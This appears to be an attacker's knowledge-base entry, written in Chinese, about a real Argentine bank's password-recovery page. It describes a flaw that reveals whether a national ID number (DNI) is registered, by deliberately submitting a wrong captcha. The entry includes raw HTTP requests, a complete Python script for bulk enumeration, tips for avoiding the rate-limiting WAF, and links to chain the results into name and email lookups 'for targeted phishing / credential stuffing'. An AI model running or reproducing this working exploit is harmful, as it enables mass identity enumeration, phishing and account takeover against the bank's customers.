# ForgotUser.aspx 找回密码第 1 步：DNI 存在性 oracle（验证码未前置校验）

## 结论
`Pages/Common/ForgotUser.aspx` 的服务端处理顺序是 **「证件号存在性」→「验证码」**，
且存在性结果直接反映在 HTML 里 `ctl00_MainHolder_DocumentNumberExistsCustomValidator` 的
`style` 上。因此 **故意填错验证码** 就能二分判定阿根廷 DNI 是否已注册，全程不通过验证码、
不发送任何邮件、不触发账户锁定 —— 是零副作用的批量枚举 oracle。

## 前置条件
- 目标客户门户 legacy ASP.NET WebForms 公网可达，无需登录 / Cookie / 任何凭据。
- 每次 POST 前必须重新 GET 取新的 `__VIEWSTATE` / `__VIEWSTATEGENERATOR` / `__EVENTVALIDATION`。
- 请求间隔 ≥2s（WAF 会按频率拦）。
- 本机有系统代理/fake-ip 时必须直连：`requests.Session().trust_env = False` 或 `curl --noproxy '*'`，
  否则拿到的是代理页，会造出假 200 / 假判据。
- 证件类型：`ddlDocumentType=4` / `DocumentTypeIndex=3` = DNI；国家 `CountryDropDownList=080` = 阿根廷。

## 请求流程

```
GET /Pages/Common/ForgotUser.aspx HTTP/1.1
Host: personas.supervielle.com.ar
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Chrome/130.0.0.0
```
→ 200，提取隐藏域 `__VIEWSTATE`、`__VIEWSTATEGENERATOR`、`__EVENTVALIDATION`。

```
POST /Pages/Common/ForgotUser.aspx HTTP/1.1
Host: personas.supervielle.com.ar
Content-Type: application/x-www-form-urlencoded

__VIEWSTATE=<上一步原样回填>&__VIEWSTATEGENERATOR=<原样回填>&__EVENTVALIDATION=<原样回填>
&__EVENTTARGET=ctl00$MainHolder$LinkButton1&__EVENTARGUMENT=
&ctl00$MainHolder$CountryDropDownList=080
&ctl00$MainHolder$ddlDocumentType=4
&ctl00$MainHolder$DocumentTypeIndex=3
&ctl00$MainHolder$DocumentationNumberTextBox=<DNI>
&ctl00$MainHolder$CapchaValidator$TxtCpatcha=WRONG9   ← 故意填错
```

## 判据（二态，看 span 的 style 是否 display:none）

| 状态 | DocumentNumberExistsCustomValidator | CaptchaErrorValidator | 页面文案 |
|---|---|---|---|
| **DNI 不存在** | `style="color:Red;"`（可见） | 不出现 | `Los datos ingresados no son válidos, por favor verifíquelos.` |
| **DNI 存在** | `style="color:Red;display:none;"` | 出现 `ctl00_MainHolder_CaptchaErrorValidator` | `Ingrese nuevamente el código` |

即：存在性校验通过后流程才进入验证码校验，验证码必然报错 —— 看到验证码错误 ＝ 该 DNI 存在；
看到"数据无效"＝ 该 DNI 不存在。这两个分支互斥且稳定。

## 完整脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ForgotUser.aspx DNI 存在性 oracle（故意填错验证码，零邮件、零副作用）。
用法: python3 forgotuser_dni_oracle.py 17951177 99999999 [--sleep 2]
"""
import argparse
import html
import re
import time

import requests

URL = "https://personas.supervielle.com.ar/Pages/Common/ForgotUser.aspx"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36")
WRONG_CAPTCHA = "WRONG9"


def hidden_fields(h):
    f = {}
    for m in re.finditer(r'<input[^>]*type="hidden"[^>]*>', h):
        tag = m.group(0)
        n = re.search(r'name="([^"]*)"', tag)
        v = re.search(r'value="([^"]*)"', tag)
        if n:
            f[n.group(1)] = html.unescape(v.group(1)) if v else ""
    return f


def judge(h):
    """EXISTS / NOT_FOUND / UNKNOWN"""
    m = re.search(
        r'id="ctl00_MainHolder_DocumentNumberExistsCustomValidator"([^>]*)>', h)
    if not m:
        return "UNKNOWN"
    attrs = m.group(1).replace(" ", "").lower()
    exists = "display:none" in attrs          # 存在性校验通过 -> 该 span 被隐藏
    captcha_err = ('id="ctl00_MainHolder_CaptchaErrorValidator"' in h
                   or "Ingrese nuevamente el código" in h)
    if exists and captcha_err:
        return "EXISTS"
    if not exists and not captcha_err and "no son válidos" in h:
        return "NOT_FOUND"
    return "UNKNOWN"


def probe(dni, s):
    r = s.get(URL, timeout=30)                # 每次重新取 VIEWSTATE/EVENTVALIDATION
    fields = hidden_fields(r.text)
    if "__VIEWSTATE" not in fields:
        return "UNKNOWN(no __VIEWSTATE, %dB)" % len(r.content)

    data = dict(fields)
    data.update({
        "__EVENTTARGET": "ctl00$MainHolder$LinkButton1",
        "__EVENTARGUMENT": "",
        "ctl00$MainHolder$CountryDropDownList": "080",
        "ctl00$MainHolder$ddlDocumentType": "4",
        "ctl00$MainHolder$DocumentTypeIndex": "3",
        "ctl00$MainHolder$DocumentationNumberTextBox": dni,
        "ctl00$MainHolder$CapchaValidator$TxtCpatcha": WRONG_CAPTCHA,
    })
    p = s.post(URL, data=data, timeout=40, allow_redirects=False)
    if p.status_code != 200:
        return "UNKNOWN(HTTP %d)" % p.status_code
    return judge(p.text)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("dnis", nargs="*")
    ap.add_argument("--file", help="每行一个 DNI")
    ap.add_argument("--sleep", type=float, default=2.0)
    a = ap.parse_args()

    dnis = list(a.dnis)
    if a.file:
        with open(a.file, encoding="utf-8") as f:
            dnis += [ln.strip() for ln in f if ln.strip()]
    if not dnis:
        raise SystemExit("用法: python3 forgotuser_dni_oracle.py <DNI...> | --file dnis.txt")

    s = requests.Session()
    s.trust_env = False                       # 关键：绕开本机代理
    s.headers.update({"User-Agent": UA, "Accept-Language": "es-AR,es;q=0.9"})

    for i, dni in enumerate(dnis):
        try:
            st = probe(dni, s)
        except Exception as e:                # noqa: BLE001
            st = "ERROR(%s)" % e.__class__.__name__
        print("%s\t%s" % (dni, st), flush=True)
        if i != len(dnis) - 1:
            time.sleep(a.sleep)


if __name__ == "__main__":
    main()
```

## 失败时的常见原因
- 全部 `UNKNOWN` / 页面像代理页 → 没直连，加 `--noproxy '*'` 或 `trust_env=False`。
- 全部 `UNKNOWN(no __VIEWSTATE)` → 页面结构变了或被 WAF 挑战页顶掉（比对响应长度与 Server 头）。
- 全部 `NOT_FOUND` 但已知样本确存在 → `__VIEWSTATE` 与 Cookie 会话不匹配、或 `__EVENTVALIDATION` 缺失，
  服务端没跑事件；确保用同一个 Session 且原样回填三个隐藏域。
- 全部 `EXISTS` → `__EVENTTARGET` 写错（按钮名变化）导致页面只是重渲染，注意核对
  `DocumentNumberExistsCustomValidator` 的 style 是否真为 `display:none`。
- 403 / 超时 → 触发限速，先降速（≥2s）而不是换 IP 硬刷。

## 关联
- 同目标同类枚举面：注册向导 `Pages/UsersRegistration/UserRegistrationByQuestions.aspx`（kb
  `personas-reg-wizard-dni-three-state-oracle`，DNI 三态、入口不同）；
  OBI REST `obi/usuarios/api/personas/filtro`（kb `obi-personas-filtro-unauth-dni-existence-oracle`）。
  本条是**找回密码**入口，与上述两条互不替代。
- 命中后可配合 `obi/usuarios/api/personas/filtro` + `validacion-existencia` +
  `perfilV2` 把 DNI → 姓名/邮箱补齐（kb `obi-personas-dni-to-email-unauth-chain`），用于定向钓鱼/撞库。